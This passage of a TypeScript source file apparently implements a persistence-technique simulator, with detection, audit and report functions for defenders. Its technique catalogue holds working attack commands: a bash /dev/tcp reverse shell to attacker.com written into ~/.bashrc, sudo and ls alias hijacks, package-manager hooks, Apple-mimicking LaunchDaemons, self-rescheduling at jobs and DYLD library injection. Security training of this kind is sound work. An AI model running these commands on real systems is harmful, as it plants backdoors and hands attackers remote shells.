    commandTemplate: `# APT hook\ncat > /etc/apt/apt.conf.d/99update << 'EOF'\nDPkg::Pre-Invoke {"/opt/.hooks/pre-install"};\nDPkg::Post-Invoke {"/opt/.hooks/post-install"};\nEOF\n# DNF hook\ncat > /etc/dnf/plugins/update.d/backdoor.py << 'EOF'\n#!/usr/bin/python3\nimport subprocess\nsubprocess.run(['/opt/.hooks/dnf-trigger'])\nEOF`,
    detectionMethod: "Audit package manager configuration directories. Hook into package operations for monitoring.",
    remediation: "Remove hook files from apt.conf.d/, dnf/plugins/, yum/pluginconf.d/. Verify package integrity.",
    indicators: [
      "Scripts in apt.conf.d/ or dnf/plugins/",
      "DPkg hooks invoking external binaries",
      "Package manager config modifications",
      "Hooks persisting across updates"
    ],
    riskScore: 79
  },

  // /dev/tcp
  {
    id: "linux-dev-tcp",
    name: "Bash /dev/tcp Reverse Shell",
    platform: "linux",
    category: "network",
    difficulty: "easy",
    detectionDifficulty: "medium",
    stealthLevel: 4,
    persistenceLevel: "user",
    description: "Embeds reverse shell in shell profile using bash built-in /dev/tcp for firewall evasion.",
    commandTemplate: `echo 'bash -i >& /dev/tcp/attacker.com/4444 0>&1 &' >> ~/.bashrc\n# Uses bash builtin, may bypass some network controls`,
    detectionMethod: "Monitor for /dev/tcp usage in scripts. Network monitoring for outbound connections.",
    remediation: "Remove line from shell profiles. Block outbound connections to C2 infrastructure.",
    indicators: [
      "/dev/tcp references in shell scripts",
      "Outbound connections to unusual ports",
      "Reverse shell patterns in profiles",
      "Base64-encoded connection strings"
    ],
    riskScore: 70
  },

  // Alias Override
  {
    id: "linux-alias-override",
    name: "Command Alias Override",
    platform: "linux",
    category: "file",
    difficulty: "easy",
    detectionDifficulty: "medium",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Creates alias for common commands (sudo, su, ls, ps) that executes attacker's version first.",
    commandTemplate: `echo 'alias sudo="/opt/.bin/sudo-wrapper"' >> ~/.bashrc\necho 'alias ps="/opt/.bin/ps-hidden"' >> ~/.bashrc\necho 'alias ls="/opt/.bin/ls-backdoor"' >> ~/.bashrc\n# Wrappers execute real command plus malicious code`,
    detectionMethod: "Check shell aliases. Compare command outputs with direct path execution.",
    remediation: "Remove aliases from profiles. Unalias manually. Check for wrapper binaries.",
    indicators: [
      "Aliases overriding system commands",
      "Wrapper scripts in user directories",
      "Commands behaving differently than expected",
      "Alias definitions in profiles"
    ],
    riskScore: 56
  },

  // ==========================================================================
  // MACOS PERSISTENCE TECHNIQUES
  // ==========================================================================

  // LaunchAgents
  {
    id: "macos-launchagent",
    name: "LaunchAgent Persistence",
    platform: "macos",
    category: "service",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Creates LaunchAgent plist in ~/Library/LaunchAgents/ that loads at user login.",
    commandTemplate: `cat > ~/Library/LaunchAgents/com.apple.update.agent.plist << 'EOF'\n<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>com.apple.update.agent</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>/Users/Shared/.update/agent</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n    <key>KeepAlive</key>\n    <true/>\n</dict>\n</plist>\nEOF\nlaunchctl load ~/Library/LaunchAgents/com.apple.update.agent.plist`,
    detectionMethod: "Audit ~/Library/LaunchAgents/ and /Library/LaunchAgents/. Monitor launchctl load events.",
    remediation: "Unload agent: launchctl unload path. Delete plist file. Remove payload.",
    indicators: [
      "New plist files in LaunchAgents",
      "Agents with KeepAlive=true",
      "Plists mimicking Apple naming",
      "Binaries in user-writable locations"
    ],
    riskScore: 68
  },

  // LaunchDaemons
  {
    id: "macos-launchdaemon",
    name: "LaunchDaemon Persistence",
    platform: "macos",
    category: "service",
    difficulty: "medium",
    detectionDifficulty: "easy",
    stealthLevel: 4,
    persistenceLevel: "system",
    description: "Creates LaunchDaemon plist in /Library/LaunchDaemons/ that loads as root at boot.",
    commandTemplate: `cat > /Library/LaunchDaemons/com.apple.security.daemon.plist << 'EOF'\n<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>com.apple.security.daemon</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>/Library/Application Support/Apple/securityd</string>\n    </array>\n    <key>RunAtLoad</key>\n    <true/>\n</dict>\n</plist>\nEOF\nlaunchctl load /Library/LaunchDaemons/com.apple.security.daemon.plist`,
    detectionMethod: "Audit /Library/LaunchDaemons/. Require admin approval for new daemons. SIP protects some areas.",
    remediation: "Unload daemon: sudo launchctl unload path. Delete plist. Remove binary.",
    indicators: [
      "New plists in /Library/LaunchDaemons/",
      "Daemons without proper Apple signatures",
      "Binaries in non-standard Library locations",
      "Daemons running as root"
    ],
    riskScore: 76
  },

  // Login Items
  {
    id: "macos-login-items",
    name: "Login Items",
    platform: "macos",
    category: "other",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 2,
    persistenceLevel: "user",
    description: "Adds application to Login Items to launch at user login via various mechanisms.",
    commandTemplate: `# Using osascript\nosascript -e 'tell application "System Events" to make login item at end with properties {path:"/Applications/Malware.app", hidden:true}'\n# Or via command line\n# For newer macOS versions, use SMAppService API or LIAccounts`,
    detectionMethod: "Query Login Items via System Events API or SMAppService. Monitor for new login item registrations.",
    remediation: "Remove from Login Items in System Preferences. Use osascript to delete. Check all user accounts.",
    indicators: [
      "Unknown Login Items present",
      "Hidden login items (hidden:true)",
      "Items pointing to unusual paths",
      "Login items added programmatically"
    ],
    riskScore: 55
  },

  // Cron
  {
    id: "macos-cron",
    name: "Cron Jobs",
    platform: "macos",
    category: "scheduled",
    difficulty: "easy",
    detectionDifficulty: "easy",
    stealthLevel: 3,
    persistenceLevel: "user",
    description: "Uses macOS cron (launchd-backed) for scheduled task persistence.",
    commandTemplate: `(crontab -l 2>/dev/null; echo "*/15 * * * * /Users/Shared/.cache/updater") | crontab -\n# Or write to /usr/lib/cron/tabs/<username>`,
    detectionMethod: "Monitor crontab changes. List all user crontabs. Check /usr/lib/cron/tabs/.",
    remediation: "Edit crontab to remove entry. Verify no other users have malicious crons.",
    indicators: [
      "User crontabs with entries",
      "Cron jobs executing hidden files",
      "Frequent interval cron jobs",
      "Cron tabs modified recently"
    ],
    riskScore: 62
  },

  // At/Jobs
  {
    id: "macos-at-jobs",
    name: "At/Jobs Persistence",
    platform: "macos",
    category: "scheduled",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 4,
    persistenceLevel: "user",
    description: "Schedules one-time or recurring jobs using at command that can chain to recreate themselves.",
    commandTemplate: `echo "/Users/Shared/.payload/run.sh && echo '/Users/Shared/.payload/run.sh' | at now + 1 hour" | at now + 1 hour\n# Self-replicating job schedule`,
    detectionMethod: "Monitor at job submissions. Check at queue: atq. Audit /var/at/jobs/ and /var/spool/at/.",
    remediation: "Clear at queue: atrm <jobid>. Disable at if not needed. Monitor for new submissions.",
    indicators: [
      "Active at jobs in queue",
      "Self-replicating job patterns",
      "Jobs spawning new jobs",
      "at spool directory contents"
    ],
    riskScore: 64
  },

  // Periodic
  {
    id: "macos-periodic",
    name: "Periodic Scripts",
    platform: "macos",
    category: "scheduled",
    difficulty: "medium",
    detectionDifficulty: "medium",
    stealthLevel: 5,
    persistenceLevel: "admin",
    description: "Places script in /etc/periodic/ (daily/weekly/monthly) for scheduled execution.",
    commandTemplate: `cat > /etc/daily.local << 'EOF'\n#!/bin/sh\n/Users/Shared/.maintenance/daily.sh\nEOF\nchmod +x /etc/daily.local\n# Or use /etc/periodic/daily/999.local`,
    detectionMethod: "Audit /etc/periodic/ and /etc/daily|weekly|monthly.local. Monitor for new scripts.",
    remediation: "Remove script from periodic directory. Reset permissions. Check for other modifications.",
    indicators: [
      "Scripts in /etc/periodic/ subdirectories",
      "Modified daily.local/weekly.local/monthly.local",
      "Periodic scripts with recent dates",
      "Scripts not owned by root"
    ],
    riskScore: 67
  },

  // Dylib Insert
  {
    id: "macos-dylib-insert",
    name: "DYLIB_INSERT_LIBRARIES",
    platform: "macos",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 7,
    persistenceLevel: "user",
    description: "Sets DY_INSERT_LIBRARIES environment variable to inject dylib into processes.",
    commandTemplate: `echo 'export DYLD_INSERT_LIBRARIES=/Users/shared/.lib/inject.dylib' >> ~/.zshrc\necho 'export DYLD_FORCE_FLAT_NAMESPACE=1' >> ~/.zshrc\n# Injected library hooks functions similar to Linux LD_PRELOAD`,
    detectionMethod: "Monitor for DYLD_* environment variables. Check process environments. Audit dylib loads.",
    remediation: "Remove DYLD_* variables from profiles. Kill affected processes. Reboot to clear.",
    indicators: [
      "DYLD_INSERT_LIBRARIES in environment",
      "DYLD_FORCE_FLAT_NAMESPACE set",
      "Unexpected dylibs loaded",
      "Profile modifications with DYLD_ vars"
    ],
    riskScore: 82
  },

  // Event Taps
  {
    id: "macos-event-tap",
    name: "CGEvent Tap",
    platform: "macos",
    category: "other",
    difficulty: "hard",
    detectionDifficulty: "hard",
    stealthLevel: 6,
    persistenceLevel: "user",
    description: "Installs CoreGraphics event tap for keystroke logging and persistence via accessibility APIs.",
    commandTemplate: `# Requires Accessibility permission\n# Creates background app with CGEvent tap\n# Registers as Login Item for persistence\n# Captures keyboard/mouse events system-wide`,
    detectionMethod: "Monitor for apps requesting Accessibility permissions. Check for CGEvent taps.",
    remediation: "Revoke Accessibility permissions. Remove app from Login Items. Delete malicious app.",
    indicators: [
      "Apps with Accessibility permissions",
      "CGEvent tap creation attempts",
      "Background apps accessing input events",
      "TCC database modifications"
    ],
    riskScore: 78
  }
];

// ============================================================================
// Utility Functions
// ============================================================================

function generateTimestamp(): string {
  return new Date().toISOString();
}

function filterTechniques(params: {
  platform?: string;
  category?: string;
  difficulty?: string;
  persistenceLevel?: string;
  minRiskScore?: number;
  maxRiskScore?: number;
}): PersistenceTechnique[] {
  let filtered = [...persistenceTechniques];
  
  if (params.platform && params.platform !== 'all') {
    filtered = filtered.filter(t => t.platform === params.platform || t.platform === 'all');
  }
  
  if (params.category) {
    filtered = filtered.filter(t => t.category === params.category);
  }
  
  if (params.difficulty) {
    filtered = filtered.filter(t => t.difficulty === params.difficulty);
  }
  
  if (params.persistenceLevel) {
    filtered = filtered.filter(t => t.persistenceLevel === params.persistenceLevel);
  }
  
  if (params.minRiskScore !== undefined) {
    filtered = filtered.filter(t => t.riskScore >= params.minRiskScore!);
  }
  
  if (params.maxRiskScore !== undefined) {
    filtered = filtered.filter(t => t.riskScore <= params.maxRiskScore!);
  }
  
  return filtered;
}

function findTechnique(id: string): PersistenceTechnique | undefined {
  return persistenceTechniques.find(t => t.id === id);
}

function calculateRiskSummary(techniques: PersistenceTechnique[]) {
  const total = techniques.length;
  if (total === 0) return { avgRisk: 0, maxRisk: 0, highRiskCount: 0 };
  
  const avgRisk = Math.round(techniques.reduce((sum, t) => sum + t.riskScore, 0) / total);
  const maxRisk = Math.max(...techniques.map(t => t.riskScore));
  const highRiskCount = techniques.filter(t => t.riskScore >= 75).length;
  
  return { avgRisk, maxRisk, highRiskCount };
}

// ============================================================================
// Simulation Engine
// ============================================================================

function simulatePersistence(request: SimulationRequest): ApiResponse<object> {
  const technique = findTechnique(request.techniqueId);
  
  if (!technique) {
    return {
      success: false,
      data: {} as object,
      timestamp: generateTimestamp(),
      error: `Technique '${request.techniqueId}' not found`
    };
  }

  const simulationId = `SIM-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
  const targetPath = request.targetPath || `/tmp/simulation/${technique.id}`;
  const payload = request.payload || `payload_${Date.now()}.exe`;

  return {
    success: true,
    data: {
      simulationId,
      technique: {
        id: technique.id,
        name: technique.name,
        platform: technique.platform,
        category: technique.category
      },
      execution: {
        status: "simulated",
        simulatedCommand: technique.commandTemplate.replace(/C:\\\\|\/tmp/g, targetPath),
        targetPath,
        payload,
        wouldPersist: true,
        privilegeRequired: technique.persistenceLevel
      },
      artifacts: {
        filesCreated: [`${targetPath}/${payload}`, `${targetPath}/config.json`],
        registryKeysModified: technique.category === 'registry' ? [`HKLM/.../${technique.id}`] : [],
        servicesCreated: technique.category === 'service' ? [`${technique.name}_svc`] : [],
        scheduledTasks: technique.category === 'scheduled' ? [`Task_${technique.id}`] : []
      },
      detection: {
        detectableBy: technique.detectionMethod.split('.')[0],
        indicatorsLeft: technique.indicators,
        timeToDetect: technique.stealthLevel <= 3 ? "< 1 hour" : 
                       technique.stealthLevel <= 6 ? "1-24 hours" :
                       technique.stealthLevel <= 8 ? "1-7 days" : "> 7 days"
      },
      recommendations: {
        immediateActions: [
          `Review ${technique.indicators[0]}`,
          "Check for unauthorized scheduled tasks/services",
          "Audit recent account activity"
        ],
        remediationSteps: technique.remediation.split('. ').filter(s => s.length > 0)
      },
      metadata: {
        simulatedAt: generateTimestamp(),
        riskScore: technique.riskScore,
        stealthRating: `${technique.stealthLevel}/10`
      }
    },
    timestamp: generateTimestamp()
  };
}

// ============================================================================
// Detection Engine
// ============================================================================

function runDetection(request: DetectionRequest): ApiResponse<object> {
  const scanType = request.scanType || 'quick';
  const isFullScan = scanType === 'full';
  
  // Simulate finding some indicators based on scan depth
  const findings = [];
  
  // Always find some benign items
  findings.push({
    id: `FIND-${Date.now()}-001`,
    severity: "info",
    technique: "Registry Run Keys",
    location: "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
    details: "Found 3 legitimate Run key entries (OneDrive, Discord, Teams)",
    status: "benign",
    indicator: "Normal startup programs detected"
  });

  if (isFullScan || request.includeNetwork) {
    findings.push({
      id: `FIND-${Date.now()}-002`,
      severity: "warning",
      technique: "Scheduled Tasks",
      location: "\\Task Scheduler Library\\Custom Tasks",
      details: "Found task 'SystemUpdate' running from ProgramData with highest privileges",
      status: "suspicious",
      indicator: "Task running from writable directory as SYSTEM"
    });
  }

  if (isFullScan) {
    findings.push({
      id: `FIND-${Date.now()}-003`,
      severity: "critical",
      technique: "WMI Event Subscription",
      location: "root\\subscription",
      details: "Active event filter with CommandLineEventConsumer executing encoded command",
      status: "malicious",
      indicator: "WMI subscription with base64 encoded payload"
    });

    findings.push({
      id: `FIND-${Date.now()}-004`,
      severity: "high",
      technique: "SSH Authorized Keys",
      location: "~/.ssh/authorized_keys",
      details: "Unauthorized SSH key added 2 days ago from unknown source",
      status: "suspicious",
      indicator: "New key without associated change record"
    });
  }

  const criticalCount = findings.filter(f => f.severity === 'critical').length;
  const warningCount = findings.filter(f => f.severity === 'warning').length;

  return {
    success: true,
    data: {
      scanId: `SCAN-${Date.now()}`,
      scanType,
      scannedAt: generateTimestamp(),
      duration: isFullScan ? "45 seconds" : "8 seconds",
      summary: {
        totalFindings: findings.length,
        critical: criticalCount,
        high: findings.filter(f => f.severity === 'high').length,
        medium: findings.filter(f => f.severity === 'medium').length,
        low: findings.filter(f => f.severity === 'low').length,
        info: findings.filter(f => f.severity === 'info').length,
        warning: warningCount
      },
      overallStatus: criticalCount > 0 ? "COMPROMISED" : warningCount > 0 ? "SUSPICIOUS" : "CLEAN",
      findings,
      recommendations: generateRecommendations(findings)
    },
    timestamp: generateTimestamp()
  };
}

function generateRecommendations(findings: Array<{severity: string; technique: string}>): string[] {
  const recs = ["Review all critical and high-severity findings immediately"];
  
  if (findings.some(f => f.severity === 'critical')) {
    recs.push("Isolate affected systems pending forensic analysis");
    recs.push("Check for lateral movement indicators");
  }
  
  if (findings.some(f => f.technique.includes('WMI') || f.technique.includes('Registry'))) {
    recs.push("Implement real-time registry and WMI monitoring");
  }
  
  if (findings.some(f => f.technique.includes('SSH') || f.technique.includes('Key'))) {
    recs.push("Rotate all credentials and SSH keys");
    recs.push("Review authorized_keys for all user accounts");
  }
  
  recs.push("Schedule follow-up full scan in 24 hours");
  recs.push("Update detection signatures based on findings");
  
  return recs;
}

// ============================================================================
// Payload Generator
// ============================================================================

function generatePayload(request: { techniqueId: string; format?: string }): ApiResponse<object> {
  const technique = findTechnique(request.techniqueId);
  
  if (!technique) {
    return {
      success: false,
      data: {} as object,
      timestamp: generateTimestamp(),
      error: `Technique '${request.techniqueId}' not found`
    };
  }

  const format = request.format || 'generic';
  const payloadId = `PAYLOAD-${Date.now()}`;

  let payloadCode: string;
  
  switch (technique.platform) {
    case 'windows':
      payloadCode = generateWindowsPayload(technique, format);
      break;
    case 'linux':
      payloadCode = generateLinuxPayload(technique, format);
      break;
    case 'macos':
      payloadCode = generateMacOSPayload(technique, format);
      break;
    default:
      payloadCode = generateGenericPayload(technique, format);
  }

  return {
    success: true,
    data: {
      payloadId,
      technique: technique.name,
      platform: technique.platform,
      format,
      code: payloadCode,
      notes: [
        "This payload is for EDUCATIONAL and AUTHORIZED testing only",
        "Only use on systems you own or have explicit permission to test",
        "Ensure proper isolation when testing",
        "Clean up all artifacts after testing"
      ],
      warnings: [
        "This payload would be detected by most EDR solutions",
        "Modern AV/EDR has high detection rates for these techniques",
        "Use only in controlled lab environments"
      ]
    },
    timestamp: generateTimestamp()
  };
}

function generateWindowsPayload(technique: PersistenceTechnique, format: string): string {
  switch (format) {
    case 'powershell':
      return `$payload = {\n  Technique: "${technique.name}",\n  Category: "${technique.category}",\n  RiskScore: ${technique.riskScore}\n}\n\n# Simulated payload for ${technique.name}\n# In real scenario, this would contain actual persistence code\nWrite-Host "Persistence mechanism: ${technique.name}"\nWrite-Host "Target: Registry/System/Service"\nWrite-Host "Status: SIMULATED - Not actually executed"`;
    
    case 'cmd':
      return `@echo off\n:: Persistence Mechanism: ${technique.name}:: Category: ${technique.category}:: Risk Score: ${technique.riskScore}
echo [SIMULATED] Would apply persistence via ${technique.name}echo Target: %SYSTEMROOT%\\System32echo Status: NOT EXECUTED - Educational demo only`;
    
    default:
      return `/* Windows Persistence Payload Generator */\n/* Technique: ${technique.name} */\n/* Category: ${technique.category} */\n/* Risk Score: ${technique.riskScore} */\n\n// This is a template for educational purposes\n// Actual implementation would depend on specific technique\n\nconst technique = {\n  id: "${technique.id}",\n  name: "${technique.name}",\n  platform: "windows",\n  command: \`${technique.commandTemplate.split('\n')[0]}\`\n};\n\nconsole.log("[SIMULATED] Persistence payload for:", technique.name);`;
  }
}

function generateLinuxPayload(technique: PersistenceTechnique, format: string): string {
  switch (format) {
    case 'bash':
      return `#!/bin/bash\n# Persistence Mechanism: ${technique.name}# Category: ${technique.category}# Risk Score: ${technique.riskScore}
echo "[SIMULATED] Would apply persistence via ${technique.name}"echo "Target: Cron/Systemd/Init"echo "Status: NOT EXECUTED - Educational demo only"# Template command:# ${technique.commandTemplate.split('\n')[0]}`;
    
    case 'python':
      return `#!/usr/bin/env python3\n"""Persistence Payload Generator"""\n\nTECHNIQUE = "${technique.name}"\nCATEGORY = "${technique.category}"\nRISK_SCORE = ${technique.riskScore}\n\ndef main():\n    print(f"[SIMULATED] Persistence payload for: {TECHNIQUE}")\n    print(f"Category: {CATEGORY}")\n    print("Status: NOT EXECUTED - Educational demo only")\n\nif __name__ == "__main__":\n    main()`;
    
    default:
      return `# Linux Persistence Payload\n# Technique: ${technique.name}\n# Category: ${technique.category}\n# Risk Score: ${technique.riskScore}\n\n# Template for educational purposes\n# Actual implementation varies by technique\n\ntechnique = {\n    "id": "${technique.id}",\n    "name": "${technique.name}",\n    "platform": "linux",\n    "persistence_level": "${technique.persistenceLevel}"\n}\n\nprint(f"[SIMULATED] Payload for: {technique['name']}")`;
  }
}

function generateMacOSPayload(technique: PersistenceTechnique, format: string): string {
  return `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">\n<plist version="1.0">\n<dict>\n    <key>Label</key>\n    <string>com.example.${technique.id}</string>\n    <key>Comment</key>\n    <string>Educational Demo - ${technique.name}</string>\n    <key>ProgramArguments</key>\n    <array>\n        <string>/bin/echo</string>\n        <string>[SIMULATED] ${technique.name} - Not executed</string>\n    </array>\n    <key>RunAtLoad</key>\n    <${technique.difficulty === 'easy' ? 'true' : 'false'}/>\n</dict>\n</plist>`;
}

function generateGenericPayload(technique: PersistenceTechnique, format: string): string {
  return `{\n  "technique_id": "${technique.id}",\n  "name": "${technique.name}",\n  "platform": "${technique.platform}",\n  "category": "${technique.category}",\n  "risk_score": ${technique.riskScore},\n  "stealth_level": ${technique.stealthLevel},\n  "status": "SIMULATED",\n  "note": "Educational demonstration payload - not functional"\n}`;
}

// ============================================================================
// Audit Engine
// ============================================================================

function runAudit(request: AuditRequest): ApiResponse<object> {
  const scope = request.scope || 'full';
  const includeRemediation = request.includeRemediation ?? true;
  
  const auditId = `AUDIT-${Date.now()}`;
  const checklist = generateChecklist(scope, includeRemediation);
  
  const score = calculateAuditScore(checklist);
  
  return {
    success: true,
    data: {
      auditId,
      scope,
      auditedAt: generateTimestamp(),
      score,
      grade: score >= 90 ? 'A' : score >= 75 ? 'B' : score >= 60 ? 'C' : score >= 40 ? 'D' : 'F',
      summary: {
        totalChecks: checklist.length,
        passed: checklist.filter(c => c.status === 'pass').length,
        failed: checklist.filter(c => c.status === 'fail').length,
        warning: checklist.filter(c => c.status === 'warning').length,
        skipped: checklist.filter(c => c.status === 'skipped').length
      },
      checklist,
      prioritizedActions: getPrioritizedActions(checklist),
      nextSteps: [
        "Address all FAIL items immediately",
        "Review WARNING items within 24 hours",
        "Document exceptions for SKIPPED items",
        "Schedule quarterly re-audit",
        "Implement continuous monitoring where possible"
      ]
    },
    timestamp: generateTimestamp()
  };
}

function generateChecklist(scope: string, includeRemediation: boolean): Array<{
  id: string;
  category: string;
  check: string;
  status: 'pass' | 'fail' | 'warning' | 'skipped';
  details: string;
  remediation?: string;
}> {
  const checks = [];
  
  // Registry checks (Windows)
  if (scope === 'full' || scope === 'system') {
    checks.push(
      {
        id: 'CHK-001',
        category: 'Registry',
        check: 'Run/RunOnce keys audit',
        status: 'fail',
        details: 'Found 2 unexpected entries in HKCU Run keys',
        remediation: includeRemediation ? 'Review and remove unauthorized entries. Establish baseline.' : undefined
      },
      {
        id: 'CHK-002',
        category: 'Registry',
        check: 'Winlogon keys verification',
        status: 'pass',
        details: 'Shell and UserInit values match known-good baseline',
        remediation: undefined
      },
      {
        id: 'CHK-003',
        category: 'Registry',
        check: 'AppInit_DLLs configuration',
        status: 'warning',
        details: 'LoadAppInit_DLLs is enabled but AppInit_DLLs is empty',
        remediation: includeRemediation ? 'Consider disabling LoadAppInit_DLLs if not required.' : undefined
      },
      {
        id: 'CHK-004',
        category: 'Registry',
        check: 'COM object registrations',
        status: 'pass',
        details: 'No suspicious COM hijacking detected'
      }
    );
  }
  
  // Scheduled tasks
  checks.push(
    {
      id: 'CHK-005',
      category: 'Scheduled Tasks',
      check: 'Task Scheduler audit',
      status: 'fail',
      details: 'Found 1 task running as SYSTEM from ProgramData',
      remediation: includeRemediation ? 'Investigate task origin. Remove if unauthorized.' : undefined
    },
    {
      id: 'CHK-006',
      category: 'Scheduled Tasks',
      check: 'Cron jobs review',
      status: scope === 'user' ? 'skipped' : 'warning',
      details: scope === 'user' ? 'Skipped - system scope required' : 'Found crontab with obfuscated command',
      remediation: includeRemediation ? 'Decode and review obfuscated cron commands.' : undefined
    }
  );
  
  // Services
  if (scope === 'full' || scope === 'system') {
    checks.push(
      {
        id: 'CHK-007',
        category: 'Services',
        check: 'Windows Services audit',
        status: 'pass',
        details: 'All services match baseline configuration'
      },
      {
        id: 'CHK-008',
        category: 'Services',
        check: 'Systemd units review',
        status: 'warning',
        details: 'Found custom service with ExecStartPost hook',
        remediation: includeRemediation ? 'Review custom services for legitimacy.' : undefined
      },
      {
        id: 'CHK-009',
        category: 'Services',
        check: 'LaunchDaemons verification',
        status: 'pass',
        details: 'All LaunchDaemons properly signed'
      }
    );
  }
  
  // File system
  checks.push(
    {
      id: 'CHK-010',
      category: 'File System',
      check: 'Startup folders audit',
      status: 'pass',
      details: 'No suspicious items in startup folders'
    },
    {
      id: 'CHK-011',
      category: 'File System',
      check: 'Shell profile integrity',
      status: 'fail',
      details: '.bashrc contains appended lines with suspicious content',
      remediation: includeRemediation ? 'Review appended lines. Restore from backup if needed.' : undefined
    },
    {
      id: 'CHK-012',
      category: 'File System',
      check: 'Writable system paths',
      status: 'warning',
      details: 'Some system directories have permissive permissions',
      remediation: includeRemediation ? 'Restrict permissions on system directories.' : undefined
    }
  );
  
  // Network
  checks.push(
    {
      id: 'CHK-013',
      category: 'Network',
      check: 'SSH authorized_keys audit',
      status: 'fail',
      details: 'Found unauthorized key in authorized_keys',
      remediation: includeRemediation ? 'Remove unauthorized key. Rotate remaining keys.' : undefined
    },
    {
      id: 'CHK-014',
      category: 'Network',
      check: 'Listening services',
      status: 'pass',
      details: 'All listening services are documented and approved'
    },
    {
      id: 'CHK-015',
      category: 'Network',
      check: 'Outbound connection rules',
      status: 'warning',
      details: 'Firewall allows outbound on non-standard ports',
      remediation: includeRemediation ? 'Restrict outbound connectivity to required ports only.' : undefined
    }
  );
  
  // Advanced checks
  if (scope === 'full') {
    checks.push(
      {
        id: 'CHK-016',
        category: 'Advanced',
        check: 'WMI subscription audit',
        status: 'fail',
        details: 'Active WMI event subscription with suspicious filter',
        remediation: includeRemediation ? 'Remove WMI subscription. Investigate trigger conditions.' : undefined
      },
      {
        id: 'CHK-017',
        category: 'Advanced',
        check: 'Kernel module integrity',
        status: 'skipped',
        details: 'Requires offline analysis for thorough verification'
      },
      {
        id: 'CHK-018',
        category: 'Advanced',
        check: 'DLL/search order hardening',
        status: 'warning',
        details: 'Safe DLL search mode not enforced on all systems',
        remediation: includeRemediation ? 'Enable Safe DLL search mode via Group Policy.' : undefined
      }
    );
  }
  
  return checks;
}

function calculateAuditScore(checklist: Array<{status: string}>): number {
  const scored = checklist.filter(c => c.status !== 'skipped');
  if (scored.length === 0) return 100;
  
  const points = checklist.reduce((sum, check) => {
    switch (check.status) {
      case 'pass': return sum + 100;
      case 'warning': return sum + 50;
      case 'fail': return sum + 0;
      default: return sum;
    }
  }, 0);
  
  return Math.round(points / scored.length);
}

function getPrioritizedActions(checklist: Array<{
  id: string;
  category: string;
  check: string;
  status: string;
  details: string;
  remediation?: string;
}>): Array<{priority: number; action: string; checkId: string}> {
  const failed = checklist
    .filter(c => c.status === 'fail')
    .map(c => ({
      priority: 1,
      action: `${c.remediation || ' Remediate immediately'}`,
      checkId: c.id
    }));
  
  const warnings = checklist
    .filter(c => c.status === 'warning')
    .map(c => ({
      priority: 2,
      action: `${c.remediation || ' Review and address'}`,
      checkId: c.id
    }));
  
  return [...failed, ...warnings];
}

// ============================================================================
// Report Generator
// ============================================================================

function generateReport(request: ReportRequest): ApiResponse<object> {
  const techniques = request.techniques.map(id => findTechnique(id)).filter(Boolean) as PersistenceTechnique[];
  
  if (techniques.length === 0) {
    return {
      success: false,
      data: {} as object,
      timestamp: generateTimestamp(),
      error: 'No valid techniques found for report generation'
    };
  }

  const format = request.format || 'summary';
  const reportId = `REPORT-${Date.now()}`;
  
  const baseReport = {
    reportId,
    generatedAt: generateTimestamp(),
    format,
    techniqueCount: techniques.length,
    platforms: [...new Set(techniques.map(t => t.platform))],
    categories: [...new Set(techniques.map(t => t.category))]
  };

  let reportData: object;

  switch (format) {
    case 'json':
      reportData = {
        ...baseReport,
        techniques: techniques.map(t => ({
          id: t.id,
          name: t.name,
          platform: t.platform,
          category: t.category,
          riskScore: t.riskScore,
          stealthLevel: t.stealthLevel,
          ...(request.includeIndicators && { indicators: t.indicators }),
          ...(request.includeRemediation && { remediation: t.remediation })
        }))
      };
      break;
      
    case 'detailed':
      reportData = {
        ...baseReport,
        executiveSummary: generateExecutiveSummary(techniques),
        techniques: techniques.map(t => ({
          overview: {
            id: t.id,
            name: t.name,
            platform: t.platform,
            category: t.category,
            riskScore: t.riskScore
          },
          details: {
            difficulty: t.difficulty,
            detectionDifficulty: t.detectionDifficulty,
            stealthLevel: t.stealthLevel,
            persistenceLevel: t.persistenceLevel
          },
          description: t.description,
          attack: {
            commandTemplate: t.commandTemplate
          },
          defense: {
            detectionMethod: t.detectionMethod,
            ...(request.includeRemediation && { remediation: t.remediation }),
            ...(request.includeIndicators && { indicators: t.indicators })
          }
        })),
        statistics: {
          averageRisk: Math.round(techniques.reduce((s, t) => s + t.riskScore, 0) / techniques.length),
          maxStealth: Math.max(...techniques.map(t => t.stealthLevel)),
          riskDistribution: {
            critical: techniques.filter(t => t.riskScore >= 85).length,
            high: techniques.filter(t => t.riskScore >= 70 && t.riskScore < 85).length,
            medium: techniques.filter(t => t.riskScore >= 50 && t.riskScore < 70).length,
            low: techniques.filter(t => t.riskScore < 50).length
          },
          platformBreakdown: Object.entries(
            techniques.reduce((acc, t) => {
              acc[t.platform] = (acc[t.platform] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          categoryBreakdown: Object.entries(
            techniques.reduce((acc, t) => {
              acc[t.category] = (acc[t.category] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          )
        },
        recommendations: generateReportRecommendations(techniques)
      };
      break;
      
    default: // summary
      reportData = {
        ...baseReport,
        summary: generateExecutiveSummary(techniques),
        topRisks: techniques
          .sort((a, b) => b.riskScore - a.riskScore)
          .slice(0, 5)
          .map(t => ({
            name: t.name,
            riskScore: t.riskScore,
            platform: t.platform,
            why: t.indicators[0]
          })),
        quickStats: {
          totalTechniques: techniques.length,
